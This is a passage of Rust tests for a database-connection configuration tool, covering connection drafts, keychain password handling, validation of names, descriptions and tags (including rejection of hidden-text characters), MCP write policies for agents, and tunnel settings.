fn sqlite_drafts_keep_repository_paths_portable_and_drop_network_fields() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-sqlite");
    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        engine: Engine::Sqlite,
        folder: String::new(),
        name: "Local shop".into(),
        database: fx.repo().join("data").join("shop.db").display().to_string(),
        host: "ignored".into(),
        user: "ignored".into(),
        // A tunnel would mean a file on a server (ADR-018): none here.
        tunnel: String::new(),
        password: PasswordChoice::Prompt,
        mcp_exposed: false,
        mcp_writes: WritePolicy::Deny,
        ..postgres_draft()
    };
    let file = draft.to_file(&config).unwrap();
    assert_eq!(file.database.as_deref(), Some("data/shop.db"));
    assert_eq!(
        (file.host, file.user, file.password, file.tunnel),
        (None, None, None, None)
    );
    assert_eq!(file.tls, Default::default());

    // Outside the repository (or for personal connections) the path is kept as typed.
    let outside = std::env::temp_dir()
        .join("elsewhere.db")
        .display()
        .to_string();
    let personal = ConnectionDraft {
        source: Source::User,
        database: outside.clone(),
        ..draft
    };
    assert_eq!(personal.to_file(&config).unwrap().database, Some(outside));
}

#[test]
fn drafts_never_overwrite_and_undo_the_file_if_the_keychain_fails() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-conflict");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let draft = postgres_draft();
    add_connection(&config, &draft, Some(&Secret::new("first")), &backend).unwrap();
    // Same identifier: refused, and the stored password of the existing one is untouched.
    assert!(add_connection(&config, &draft, Some(&Secret::new("second")), &backend).is_err());
    assert_eq!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&repo_account(&fx, "prod/eu/orders-prod"))
            .map(String::as_str),
        Some("first")
    );

    let locked = FakeBackend {
        fail_keychain: true,
        ..FakeBackend::default()
    };
    let other = ConnectionDraft {
        name: "Billing".into(),
        ..postgres_draft()
    };
    let err = add_connection(&config, &other, Some(&Secret::new("x")), &locked).unwrap_err();
    assert!(matches!(err, ResolveError::Secret { .. }), "{err}");
    assert!(
        !fx.repo()
            .join(".spelaion/connections/prod/eu/billing.toml")
            .exists()
    );
}

/// What the keychain of a [`FakeBackend`] holds under `account`.
fn held(backend: &FakeBackend, account: &str) -> Option<String> {
    backend.keychain.lock().unwrap().get(account).cloned()
}

/// Whatever is saved under the name of a connection that does not exist was another's (SDB-847).
#[test]
fn a_new_connection_only_has_the_password_typed_for_it() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("leftover-new");
    let config = load(Some(&fx.repo()), &fx.user());
    let account = repo_account(&fx, "prod/eu/orders-prod");
    let path = fx
        .repo()
        .join(".spelaion/connections/prod/eu/orders-prod.toml");
    let leftover = || FakeBackend {
        keychain: Mutex::new(BTreeMap::from([(account.clone(), "another's".into())])),
        ..FakeBackend::default()
    };
    let mut draft = postgres_draft();
    draft.password = PasswordChoice::Keychain;
    for (typed, kept) in [
        (None, None),
        (Some(Secret::new("")), None),
        (Some(Secret::new("typed")), Some("typed")),
    ] {
        let backend = leftover();
        add_connection(&config, &draft, typed.as_ref(), &backend).unwrap();
        assert_eq!(held(&backend, &account).as_deref(), kept);
        // One that is there already is refused, and keeps its own.
        assert!(add_connection(&config, &draft, None, &backend).is_err());
        assert_eq!(held(&backend, &account).as_deref(), kept);
        std::fs::remove_file(&path).unwrap();
    }

    // What cannot be forgotten is said, and no connection is left that would use it.
    let locked = FakeBackend {
        fail_keychain: true,
        ..leftover()
    };
    let error = add_connection(&config, &draft, None, &locked).unwrap_err();
    assert!(matches!(error, ResolveError::Secret { .. }), "{error}");
    assert!(!path.exists());
    // Without a keychain there is nothing to forget.
    let none = FakeBackend {
        no_keychain: true,
        ..FakeBackend::default()
    };
    add_connection(&config, &draft, None, &none).unwrap();
}

#[test]
fn a_connection_that_starts_saving_its_password_only_has_the_one_typed() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("leftover-edited");
    let account = repo_account(&fx, "prod/eu/orders-prod");
    let backend = FakeBackend::default();
    let mut draft = postgres_draft();
    let edit = |draft: &ConnectionDraft, typed: Option<&str>| {
        let config = load(Some(&fx.repo()), &fx.user());
        let typed = typed.map(Secret::new);
        let id = ws("prod/eu/orders-prod");
        spelaion_config::update_connection(&config, &id, draft, typed.as_ref(), &backend).unwrap();
    };
    draft.password = PasswordChoice::Prompt;
    let config = load(Some(&fx.repo()), &fx.user());
    add_connection(&config, &draft, None, &backend).unwrap();
    for (typed, kept) in [(None, None), (Some("typed"), Some("typed"))] {
        draft.password = PasswordChoice::Prompt;
        edit(&draft, None);
        backend
            .keychain_set(&account, "another's")
            .expect("saving the leftover");
        draft.password = PasswordChoice::Keychain;
        edit(&draft, typed);
        assert_eq!(held(&backend, &account).as_deref(), kept);
    }
    // One that saved it already keeps it when none is typed.
    draft.description = "Edited".into();
    edit(&draft, None);
    assert_eq!(held(&backend, &account).as_deref(), Some("typed"));
}

#[test]
fn invalid_drafts_explain_what_is_wrong() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-invalid");
    let config = load(Some(&fx.repo()), &fx.user());
    let error = |draft: ConnectionDraft| draft.to_file(&config).unwrap_err().message;
    assert!(
        error(ConnectionDraft {
            host: " ".into(),
            ..postgres_draft()
        })
        .contains("host")
    );
    assert!(
        error(ConnectionDraft {
            name: "!!".into(),
            ..postgres_draft()
        })
        .contains("name")
    );
    assert!(
        error(ConnectionDraft {
            folder: "ok/!!".into(),
            ..postgres_draft()
        })
        .contains("folder")
    );
    assert!(
        error(ConnectionDraft {
            tunnel: "nope".into(),
            ..postgres_draft()
        })
        .contains("nope")
    );
    for var in ["", "1ABC", "A-B", "A B", "$X"] {
        let draft = ConnectionDraft {
            password: PasswordChoice::Env(var.into()),
            ..postgres_draft()
        };
        assert!(error(draft).contains("environment variable"), "{var}");
    }
    let no_repo = load(None, &fx.user());
    assert!(
        postgres_draft()
            .to_file(&no_repo)
            .unwrap_err()
            .message
            .contains("repository")
    );
}

/// The form marks each field to fill in or to correct (SDB-741): which ones and why is the
/// core's, all at once and in the form's order.
#[test]
fn a_draft_says_which_fields_it_lacks() {
    let _turn = crate::serial::file_turn(module_path!());
    use spelaion_config::{ConnectionField as Field, FieldReason::*, KubernetesDraft};
    let fx = Fixture::new("draft-fields");
    fx.write(
        "user/tunnels/bastion.toml",
        "schema_version = 1\n[[hops]]\nhost = \"bastion.example.com\"\nuser = \"me\"\n",
    );
    fx.write(
        "user/tunnels/cluster.toml",
        "schema_version = 1\n[kubernetes]\nresource = \"svc/orders\"\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let problems = |draft: &ConnectionDraft| {
        draft
            .field_problems(&config, false)
            .into_iter()
            .map(|problem| (problem.field, problem.reason))
            .collect::<Vec<_>>()
    };
    let empty = ConnectionDraft {
        source: Source::User,
        folder: String::new(),
        name: " ".into(),
        host: String::new(),
        database: String::new(),
        user: String::new(),
        ..postgres_draft()
    };
    let all = [
        (Field::Name, Missing),
        (Field::Host, Missing),
        (Field::Database, Missing),
        (Field::User, Missing),
    ];
    assert_eq!(problems(&empty), all);
    assert_eq!(problems(&postgres_draft()), []);

    // What saving refuses is what the form is told, field by field.
    let mut filled = empty.clone();
    for (field, _) in all {
        assert!(filled.to_file(&config).is_err(), "{field:?} is missing");
        assert_eq!(problems(&filled)[0].0, field);
        match field {
            Field::Name => filled.name = "Orders".into(),
            Field::Host => filled.host = "db.internal".into(),
            Field::Database => filled.database = "orders".into(),
            Field::User => filled.user = "app".into(),
            other => panic!("{other:?}"),
        }
    }
    filled.to_file(&config).unwrap();
    assert_eq!(problems(&filled), []);

    // A file engine: its file, and no server nor login.
    let file = ConnectionDraft {
        engine: Engine::Sqlite,
        ..empty.clone()
    };
    assert_eq!(
        problems(&file),
        [(Field::Name, Missing), (Field::Database, Missing)]
    );
    // MySQL opens with no default database.
    let mysql = ConnectionDraft {
        engine: Engine::Mysql,
        name: "日本".into(),
        ..empty.clone()
    };
    assert_eq!(
        problems(&mysql),
        [
            (Field::Name, Unusable),
            (Field::Host, Missing),
            (Field::User, Missing)
        ]
    );
    // An edited connection keeps its file, whatever its name becomes.
    assert_eq!(
        mysql.field_problems(&config, true)[0].field,
        Field::Host,
        "a name with no letter is only a problem for a new file"
    );

    // An SSH profile leads to a host, which has to be named; a Kubernetes one does not.
    let without_host = ConnectionDraft {
        host: String::new(),
        ..filled.clone()
    };
    let through = |tunnel: &str| ConnectionDraft {
        tunnel: tunnel.into(),
        ..without_host.clone()
    };
    assert_eq!(problems(&through("bastion")), [(Field::Host, Missing)]);
    assert_eq!(problems(&through("cluster")), []);
    let kubernetes = ConnectionDraft {
        kubernetes: Some(KubernetesDraft::default()),
        ..without_host.clone()
    };
    assert_eq!(
        problems(&kubernetes),
        [(Field::KubernetesResource, Missing)]
    );

    for (variable, reason) in [(" ", Missing), ("1ABC", Unusable), ("A-B", Unusable)] {
        let draft = ConnectionDraft {
            password: PasswordChoice::Env(variable.into()),
            ..filled.clone()
        };
        assert_eq!(
            problems(&draft),
            [(Field::PasswordVariable, reason)],
            "{variable}"
        );
    }
}

/// An error about a draft with no name yet names no file, so nothing goes before its message.
#[test]
fn an_error_about_no_file_is_only_its_message() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-no-file");
    let config = load(Some(&fx.repo()), &fx.user());
    let unnamed = ConnectionDraft {
        name: String::new(),
        ..postgres_draft()
    };
    assert_eq!(
        unnamed.to_file(&config).unwrap_err().to_string(),
        "the name needs at least one letter or digit"
    );
}

#[test]
fn drafts_resolve_for_testing_with_the_same_trust_rules() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-resolve");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let untrusted = TrustStore::load(&fx.user()).unwrap();
    assert!(matches!(
        Resolver::new(&config, &untrusted, &backend).resolve_draft(&postgres_draft()),
        Err(ResolveError::Untrusted { .. })
    ));
    // Nothing is stored yet, so a keychain draft asks for the typed password.
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_draft(&postgres_draft())
        .unwrap();
    assert_eq!(
        resolved.password,
        Password::Prompt {
            save_to: Some(repo_account(&fx, "prod/eu/orders-prod"))
        }
    );
    assert_eq!(resolved.params.host, "db.internal");
    assert!(
        !fx.repo().join(".spelaion/connections/prod").exists(),
        "testing writes nothing"
    );

    let personal = ConnectionDraft {
        source: Source::User,
        ..postgres_draft()
    };
    let resolved = Resolver::new(&config, &untrusted, &backend)
        .resolve_draft(&personal)
        .unwrap();
    assert_eq!(resolved.id.to_string(), "~/prod/eu/orders-prod");
}

const HAND_WRITTEN: &str = "# Orders database: owned by the data team\nschema_version = 1\nname = \"Orders\"\nengine = \"postgres\"\nhost = \"db.internal\" # primary\ndatabase = \"orders\"\nuser = \"app\"\npassword = { secret = \"keychain\" }\n\n[mcp]\nexposed = true\nmax_rows = 50 # agents get few rows\nwrites = \"deny\"\n";

#[test]
fn drafts_round_trip_existing_connections() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-roundtrip");
    fx.write("repo/.spelaion/connections/team/orders.toml", HAND_WRITTEN);
    fx.write(
        "repo/.spelaion/connections/vault.toml",
        "schema_version = 1\nengine = \"postgres\"\nhost = \"h\"\ndatabase = \"d\"\nuser = \"u\"\npassword = { secret = \"op://Infra/db/password\" }\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft::from_entry(config.connection(&ws("team/orders")).unwrap());
    assert_eq!(draft.folder, "team");
    assert_eq!(draft.name, "Orders");
    assert_eq!(draft.password, PasswordChoice::Keychain);
    assert!(draft.mcp_exposed);
    // A reference the form cannot build is shown and kept as is.
    let vault = ConnectionDraft::from_entry(config.connection(&ws("vault")).unwrap());
    assert_eq!(
        vault.password,
        PasswordChoice::Other("op://Infra/db/password".into())
    );
    assert_eq!(vault.name, "vault");
}

#[test]
fn editing_keeps_comments_and_settings_the_form_does_not_show() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-edit");
    let path = fx.write("repo/.spelaion/connections/team/orders.toml", HAND_WRITTEN);
    let config = load(Some(&fx.repo()), &fx.user());
    let id = ws("team/orders");
    let backend = FakeBackend::default();
    backend
        .keychain_set(&repo_account(&fx, "team/orders"), "old")
        .unwrap();
    let draft = ConnectionDraft {
        name: "Orders (EU)".into(),
        host: "db-eu.internal".into(),
        port: Some(6543),
        tls_mode: TlsModeConfig::Require,
        // Folder and layer cannot move a connection: the file stays where it is.
        folder: "elsewhere".into(),
        source: Source::User,
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &draft, None, &backend).unwrap();

    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.starts_with("# Orders database: owned by the data team\n"),
        "{content}"
    );
    assert!(
        content.contains("host = \"db-eu.internal\" # primary"),
        "{content}"
    );
    assert!(
        content.contains("max_rows = 50 # agents get few rows"),
        "{content}"
    );
    assert!(content.contains("writes = \"deny\""), "{content}");
    assert!(content.contains("port = 6543"), "{content}");
    assert!(content.contains("[tls]\nmode = \"require\""), "{content}");
    assert!(!fx.user().join("connections/elsewhere").exists());
    // An empty password keeps the stored one.
    assert_eq!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&repo_account(&fx, "team/orders"))
            .map(String::as_str),
        Some("old")
    );

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    assert_eq!(config.connection(&id).unwrap().name(), "Orders (EU)");
    assert_eq!(config.connection(&id).unwrap().file.mcp.max_rows, Some(50));
}

#[test]
fn descriptions_are_saved_edited_and_validated() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-description");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();

    // Trimmed, with `\n` line breaks, and written readable: multi-line in the file.
    let draft = ConnectionDraft {
        description: "  Orders of the EU shop.\r\nAsk #data before heavy queries.\n ".into(),
        ..postgres_draft()
    };
    let file = draft.to_file(&config).unwrap();
    assert_eq!(
        file.description.as_deref(),
        Some("Orders of the EU shop.\nAsk #data before heavy queries.")
    );
    let id = add_connection(&config, &draft, None, &backend).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.connection(&id).unwrap();
    let content = std::fs::read_to_string(&entry.file_path).unwrap();
    assert!(
        content.contains("Orders of the EU shop.\nAsk #data before heavy queries."),
        "{content}"
    );
    assert_eq!(
        ConnectionDraft::from_entry(entry).description,
        "Orders of the EU shop.\nAsk #data before heavy queries."
    );
    // Blank is none: the key is not written.
    let blank = ConnectionDraft {
        description: " \n ".into(),
        ..postgres_draft()
    };
    assert_eq!(blank.to_file(&config).unwrap().description, None);

    // Too long, or with characters that hide text, is refused.
    let error = |description: String| {
        ConnectionDraft {
            description,
            ..postgres_draft()
        }
        .to_file(&config)
        .unwrap_err()
        .to_string()
    };
    let longest = "x".repeat(ConnectionFile::MAX_DESCRIPTION);
    assert!(
        ConnectionDraft {
            description: longest.clone(),
            ..postgres_draft()
        }
        .to_file(&config)
        .is_ok()
    );
    assert!(error(format!("{longest}x")).contains("at most 2000"));
    assert!(error("hidden \u{1b}[8m text".into()).contains("only hold text"));
    assert!(error("reversed \u{202e}txet".into()).contains("only hold text"));
    assert!(error("zero\u{200b}width".into()).contains("only hold text"));
    // Hand-written files are held to the same rules.
    fx.write(
        "repo/.spelaion/connections/bad.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"a.db\"\ndescription = \"a\\u0000b\"\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(
        config
            .problems
            .iter()
            .any(|p| p.to_string().contains("only hold text")),
        "{:?}",
        config.problems
    );

    // Editing adds it right after the name, changes it in place and removes it.
    let path = fx.write("repo/.spelaion/connections/orders.toml", HAND_WRITTEN);
    let id = ws("orders");
    let config = load(Some(&fx.repo()), &fx.user());
    let described = ConnectionDraft {
        description: "Line one\nline two".into(),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &described, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.starts_with("# Orders database: owned by the data team\nschema_version = 1\nname = \"Orders\"\ndescription = "),
        "{content}"
    );
    assert!(
        content.contains("host = \"db.internal\" # primary"),
        "{content}"
    );
    let config = load(Some(&fx.repo()), &fx.user());
    assert_eq!(
        config.connection(&id).unwrap().file.description.as_deref(),
        Some("Line one\nline two")
    );
    let cleared = ConnectionDraft {
        description: String::new(),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &cleared, None, &backend).unwrap();
    assert_eq!(std::fs::read_to_string(&path).unwrap(), HAND_WRITTEN);
}

fn tags(list: &[&str]) -> Vec<String> {
    list.iter().map(|t| t.to_string()).collect()
}

#[test]
fn tags_are_normalised_validated_and_edited() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-tags");
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();

    // Trimmed, single spaces, empty ones dropped, the first spelling of a repeat kept.
    let draft = ConnectionDraft {
        tags: tags(&[" billing ", "EU", "", "eu", "  ", "team  data", "Billing"]),
        ..postgres_draft()
    };
    assert_eq!(
        draft.to_file(&config).unwrap().tags,
        ["billing", "EU", "team data"]
    );
    let id = add_connection(&config, &draft, None, &backend).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    let entry = config.connection(&id).unwrap();
    assert_eq!(
        ConnectionDraft::from_entry(entry).tags,
        ["billing", "EU", "team data"]
    );
    let content = std::fs::read_to_string(&entry.file_path).unwrap();
    assert!(
        content.contains("tags = [") && content.contains("\"team data\""),
        "{content}"
    );

    // Limits: length, count, commas and hidden characters.
    let error = |list: Vec<String>| {
        ConnectionDraft {
            tags: list,
            ..postgres_draft()
        }
        .to_file(&config)
        .unwrap_err()
        .to_string()
    };
    let longest = "x".repeat(ConnectionFile::MAX_TAG);
    let at_most: Vec<String> = (0..ConnectionFile::MAX_TAGS)
        .map(|i| format!("t{i}"))
        .collect();
    assert!(
        ConnectionDraft {
            tags: [vec![longest.clone()], at_most[1..].to_vec()].concat(),
            ..postgres_draft()
        }
        .to_file(&config)
        .is_ok()
    );
    assert!(error(vec![format!("{longest}x")]).contains("longer than 32"));
    let too_many: Vec<String> = (0..=ConnectionFile::MAX_TAGS)
        .map(|i| format!("t{i}"))
        .collect();
    assert!(error(too_many).contains("at most 20 tags"));
    assert!(error(tags(&["a,b"])).contains("without commas"));
    assert!(error(tags(&["esc\u{1b}[8m"])).contains("without commas"));
    assert!(error(tags(&["rtl\u{202e}"])).contains("without commas"));

    // Hand-written files are held to the same rules: no repeats ignoring case, no padding.
    for (name, list) in [
        ("repeated", "[\"eu\", \"EU\"]"),
        ("padded", "[\" eu\"]"),
        ("empty", "[\"\"]"),
        ("tab", "[\"a\\tb\"]"),
        ("newline", "[\"a\\nb\"]"),
    ] {
        fx.write(
            &format!("repo/.spelaion/connections/{name}.toml"),
            &format!(
                "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"a.db\"\ntags = {list}\n"
            ),
        );
    }
    let config = load(Some(&fx.repo()), &fx.user());
    for name in ["repeated", "padded", "empty", "tab", "newline"] {
        assert!(
            config.connection(&ws(name)).is_none(),
            "{name} was accepted"
        );
    }
    assert!(
        config
            .problems
            .iter()
            .any(|p| p.to_string().contains("tag \"EU\" is repeated")),
        "{:?}",
        config.problems
    );

    // Editing adds them after the description (or the name), changes and removes them.
    let path = fx.write("repo/.spelaion/connections/orders.toml", HAND_WRITTEN);
    let id = ws("orders");
    let config = load(Some(&fx.repo()), &fx.user());
    let tagged = ConnectionDraft {
        tags: tags(&["billing", "eu"]),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &tagged, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.starts_with("# Orders database: owned by the data team\nschema_version = 1\nname = \"Orders\"\ntags = [\"billing\", \"eu\"]\nengine"),
        "{content}"
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let described = ConnectionDraft {
        description: "Orders".into(),
        tags: tags(&["eu"]),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &described, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(
        content.contains("name = \"Orders\"\ndescription = \"Orders\"\ntags = [\"eu\"]\n"),
        "{content}"
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let cleared = ConnectionDraft {
        description: String::new(),
        tags: Vec::new(),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &cleared, None, &backend).unwrap();
    assert_eq!(std::fs::read_to_string(&path).unwrap(), HAND_WRITTEN);
}

#[test]
fn the_form_lets_agents_read_write_after_approval_or_write() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-mcp-writes");
    let id = ws("orders");
    let backend = FakeBackend::default();
    let choices = [
        (WritePolicy::Deny, "deny"),
        (WritePolicy::Confirm, "confirm"),
        (WritePolicy::Allow, "allow"),
    ];
    // ADR-071: every choice from every other, starting from a file that says it by hand.
    for (before, before_text) in choices {
        for (after, after_text) in choices {
            let path = fx.write(
                "repo/.spelaion/connections/orders.toml",
                &HAND_WRITTEN.replace("writes = \"deny\"", &format!("writes = \"{before_text}\"")),
            );
            let config = load(Some(&fx.repo()), &fx.user());
            let draft = ConnectionDraft::from_entry(config.connection(&id).unwrap());
            // Opening the file shows its choice.
            assert_eq!(draft.mcp_writes, before, "{before_text}");

            let chosen = ConnectionDraft {
                mcp_writes: after,
                ..draft
            };
            spelaion_config::update_connection(&config, &id, &chosen, None, &backend).unwrap();
            let content = std::fs::read_to_string(&path).unwrap();
            if before == after {
                assert!(
                    content.contains(&format!("writes = \"{before_text}\"")),
                    "an unchanged choice keeps its line: {content}"
                );
            } else if after == WritePolicy::Deny {
                // Reading only is the default, so the key goes away.
                assert!(!content.contains("writes"), "{content}");
            } else {
                assert!(
                    content.contains(&format!("writes = \"{after_text}\"")),
                    "{before_text} → {after_text}: {content}"
                );
            }
            assert!(
                content.contains("max_rows = 50 # agents get few rows"),
                "{content}"
            );
            let config = load(Some(&fx.repo()), &fx.user());
            let entry = config.connection(&id).unwrap();
            assert_eq!(entry.file.mcp.writes, after, "{before_text} → {after_text}");
            assert_eq!(ConnectionDraft::from_entry(entry).mcp_writes, after);
        }
    }

    // A choice nobody touches is kept by unrelated edits.
    let path = fx.write(
        "repo/.spelaion/connections/orders.toml",
        &HAND_WRITTEN.replace("writes = \"deny\"", "writes = \"confirm\""),
    );
    let config = load(Some(&fx.repo()), &fx.user());
    let renamed = ConnectionDraft {
        name: "Orders (EU)".into(),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    spelaion_config::update_connection(&config, &id, &renamed, None, &backend).unwrap();
    let content = std::fs::read_to_string(&path).unwrap();
    assert!(content.contains("writes = \"confirm\""), "{content}");

    // New connections say their choice in their file.
    for (choice, _) in choices {
        let file = ConnectionDraft {
            mcp_writes: choice,
            ..postgres_draft()
        }
        .to_file(&config)
        .unwrap();
        assert_eq!(file.mcp.writes, choice);
    }
}

#[test]
fn editing_the_password_updates_or_forgets_the_keychain_entry() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-edit-password");
    let path = fx.write("repo/.spelaion/connections/orders.toml", HAND_WRITTEN);
    let id = ws("orders");
    let backend = FakeBackend::default();
    backend
        .keychain_set(&repo_account(&fx, "orders"), "old")
        .unwrap();

    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft::from_entry(config.connection(&id).unwrap());
    spelaion_config::update_connection(&config, &id, &draft, Some(&Secret::new("new")), &backend)
        .unwrap();
    assert_eq!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&repo_account(&fx, "orders"))
            .map(String::as_str),
        Some("new")
    );
    assert!(!std::fs::read_to_string(&path).unwrap().contains("new\""));

    let prompt = ConnectionDraft {
        password: PasswordChoice::Prompt,
        ..draft.clone()
    };
    spelaion_config::update_connection(&config, &id, &prompt, None, &backend).unwrap();
    assert!(
        backend
            .keychain
            .lock()
            .unwrap()
            .get(&repo_account(&fx, "orders"))
            .is_none()
    );
    assert!(
        std::fs::read_to_string(&path)
            .unwrap()
            .contains("secret = \"prompt\"")
    );

    // If the keychain fails, the file goes back to what it was.
    let config = load(Some(&fx.repo()), &fx.user());
    let before = std::fs::read_to_string(&path).unwrap();
    let locked = FakeBackend {
        fail_keychain: true,
        ..FakeBackend::default()
    };
    let back_to_keychain = ConnectionDraft {
        password: PasswordChoice::Keychain,
        ..draft
    };
    assert!(
        spelaion_config::update_connection(
            &config,
            &id,
            &back_to_keychain,
            Some(&Secret::new("x")),
            &locked
        )
        .is_err()
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), before);
}

#[test]
fn invalid_edits_leave_the_file_untouched() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-edit-invalid");
    let path = fx.write("repo/.spelaion/connections/orders.toml", HAND_WRITTEN);
    let config = load(Some(&fx.repo()), &fx.user());
    let id = ws("orders");
    let draft = ConnectionDraft::from_entry(config.connection(&id).unwrap());
    let backend = FakeBackend::default();
    for broken in [
        ConnectionDraft {
            host: String::new(),
            ..draft.clone()
        },
        ConnectionDraft {
            name: "  ".into(),
            ..draft.clone()
        },
        ConnectionDraft {
            tunnel: "missing".into(),
            ..draft.clone()
        },
    ] {
        assert!(spelaion_config::update_connection(&config, &id, &broken, None, &backend).is_err());
        assert_eq!(std::fs::read_to_string(&path).unwrap(), HAND_WRITTEN);
    }
    assert!(
        spelaion_config::update_connection(&config, &ws("missing"), &draft, None, &backend)
            .is_err()
    );
}

#[test]
fn deleting_removes_the_file_its_password_and_empty_folders() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-delete");
    let path = fx.write(
        "repo/.spelaion/connections/prod/eu/orders.toml",
        HAND_WRITTEN,
    );
    let keep = fx.write(
        "repo/.spelaion/connections/prod/other.toml",
        "schema_version = 1\nengine = \"sqlite\"\ndatabase = \"a.db\"\n",
    );
    let backend = FakeBackend::default();
    backend
        .keychain_set(&repo_account(&fx, "prod/eu/orders"), "secret")
        .unwrap();
    backend
        .keychain_set(&repo_account(&fx, "prod/other"), "unrelated")
        .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());

    spelaion_config::delete_connection(&config, &ws("prod/eu/orders"), &backend).unwrap();
    assert!(!path.exists());
    assert!(!fx.repo().join(".spelaion/connections/prod/eu").exists());
    assert!(keep.exists(), "folders still in use are kept");
    assert!(fx.repo().join(".spelaion/connections").exists());
    let keychain = backend.keychain.lock().unwrap();
    assert!(keychain.get(&repo_account(&fx, "prod/eu/orders")).is_none());
    assert_eq!(
        keychain
            .get(&repo_account(&fx, "prod/other"))
            .map(String::as_str),
        Some("unrelated")
    );
    drop(keychain);

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.connection(&ws("prod/eu/orders")).is_none());
    assert!(spelaion_config::delete_connection(&config, &ws("prod/eu/orders"), &backend).is_err());
}

#[test]
fn testing_an_edit_finds_the_stored_password_even_after_renaming() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("draft-edit-resolve");
    fx.write("repo/.spelaion/connections/orders.toml", HAND_WRITTEN);
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    backend
        .keychain_set(&repo_account(&fx, "orders"), "stored")
        .unwrap();
    let id = ws("orders");
    let draft = ConnectionDraft {
        name: "Renamed".into(),
        ..ConnectionDraft::from_entry(config.connection(&id).unwrap())
    };
    let resolved = Resolver::new(&config, &fx.trusted(), &backend)
        .resolve_edit(&id, &draft)
        .unwrap();
    assert_eq!(resolved.password, Password::Value(Secret::new("stored")));
    assert_eq!(resolved.name, "Renamed");
}

fn hop(host: &str, user: &str, auth: Vec<SshAuth>, password: PasswordChoice) -> HopDraft {
    HopDraft {
        host: host.into(),
        port: None,
        user: user.into(),
        auth,
        identity_file: String::new(),
        password,
    }
}

fn two_hop_tunnel() -> TunnelDraft {
    TunnelDraft {
        before: None,
        source: Source::Workspace,
        name: "Bastion EU".into(),
        hops: vec![
            hop(
                "jump.example.com",
                "ana",
                vec![SshAuth::Agent],
                PasswordChoice::None,
            ),
            hop(
                "10.0.0.5",
                "deploy",
                vec![SshAuth::Password],
                PasswordChoice::Keychain,
            ),
        ],
        options: TunnelDraftOptions::default(),
        proxy: None,
        kubernetes: None,
        ssm: None,
    }
}

fn kubernetes_connection(resource: &str) -> ConnectionDraft {
    ConnectionDraft {
        source: Source::Workspace,
        folder: String::new(),
        name: "Orders in cluster".into(),
        description: String::new(),
        tags: Vec::new(),
        engine: Engine::Postgres,
        env: String::new(),
        host: String::new(),
        port: Some(5432),
        database: "orders".into(),
        engine_kind: None,
        external_engine: None,
        file_folder: false,
        pooler: None,
        cleartext_password: false,
        databases: Vec::new(),
        all_databases: false,
        user: "app".into(),
        password: PasswordChoice::Prompt,
        tls_mode: TlsModeConfig::Disable,
        tls_ca: String::new(),
        tls_cert: String::new(),
        tls_key: String::new(),
        tunnel: String::new(),
        local_port: None,
        sqlite3: String::new(),
        kubernetes: Some(KubernetesDraft {
            context: "kind-orders".into(),
            namespace: "shop".into(),
